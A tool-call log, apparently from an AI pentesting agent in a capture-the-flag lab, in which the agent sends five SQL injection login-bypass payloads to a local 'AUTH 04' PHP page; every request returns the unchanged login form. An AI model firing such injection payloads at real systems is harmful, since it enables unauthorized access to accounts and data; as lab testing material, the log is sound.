# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Identifier**: batch_sqli_username_query
- **Call ID**: 3IdMOQwToBQg24pDowCVQ2jvZXz

## Parameters

Parameter generation took **29.80s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "batch_do_http_request",
  "identifier": "batch_sqli_username_query",
  "params": {
    "base-url": "http://127.0.0.1:32784",
    "method": "GET",
    "redirect-times": 0,
    "concurrent": 5,
    "timeout": 10,
    "max-body-size": 4096,
    "regexp-match": "flag\\{|welcome|success|logged in|syntax error|MySQL|SQL"
  }
}

<|TOOL_PARAM_paths_rS3Ae|>
/index.php?username=%27%20OR%20%271%27%3D%271&password=test
/index.php?username=admin%27%20--%20-&password=test
/index.php?username=%27%20OR%201%3D1%23&password=test
/index.php?username=%27%20OR%20%271%27%3D%271%27%20%2F*&password=test
/index.php?username=1%27%20or%20%271%27%3D%271%27--&password=test
<|TOOL_PARAM_paths_END_rS3Ae|>
``````````

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32784
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /index.php?username=%27%20OR%20%271%27%3D%271&password=test
    /index.php?username=admin%27%20--%20-&password=test
    /index.php?username=%27%20OR%201%3D1%23&password=test
    /index.php?username=%27%20OR%20%271%27%3D%271%27%20%2F*&password=test
    /index.php?username=1%27%20or%20%271%27%3D%271%27--&password=test
redirect-times: 0
regexp-match: flag\{|welcome|success|logged in|syntax error|MySQL|SQL
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /index.php?username=1%27%20or%20%271%27%3D%271%27--&password=test -> Status: 200, Size: 3106 bytes
[info] [1/5] /index.php?username=%27%20OR%20%271%27%3D%271&password=test -> Status: 200, Size: 3106 bytes
[info] [2/5] /index.php?username=admin%27%20--%20-&password=test -> Status: 200, Size: 3106 bytes
[info] [3/5] /index.php?username=%27%20OR%201%3D1%23&password=test -> Status: 200, Size: 3106 bytes
[info] [4/5] /index.php?username=%27%20OR%20%271%27%3D%271%27%20%2F*&password=test -> Status: 200, Size: 3106 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3064827326.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /index.php?username=1%27%20or%20%271%27%3D%271%27--&password=test
Status: 200
Size: 3106 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 11:39:54 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3106


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

</body>
</html>



--- Request #1 ---
Path: /index.php?username=%27%20OR%20%271%27%3D%271&password=test
Status: 200
Size: 3106 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 11:39:54 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3106


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

</body>
</html>



--- Request #2 ---
Path: /index.php?username=admin%27%20--%20-&password=test
Status: 200
Size: 3106 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 11:39:54 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3106


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

</body>
</html>



--- Request #3 ---
Path: /index.php?username=%27%20OR%201%3D1%23&password=test
Status: 200
Size: 3106 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 11:39:54 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3106


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

</body>
</html>



--- Request #4 ---
Path: /index.php?username=%27%20OR%20%271%27%3D%271%27%20%2F*&password=test
Status: 200
Size: 3106 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 11:39:54 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3106


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

</body>
</html>




[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /index.php?username=1%27%20or%20%271%27%3D%27...   200      3106      
[info] 1      /index.php?username=%27%20OR%20%271%27%3D%271...   200      3106      
[info] 2      /index.php?username=admin%27%20--%20-&passwor...   200      3106      
[info] 3      /index.php?username=%27%20OR%201%3D1%23&passw...   200      3106      
[info] 4      /index.php?username=%27%20OR%20%271%27%3D%271...   200      3106      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
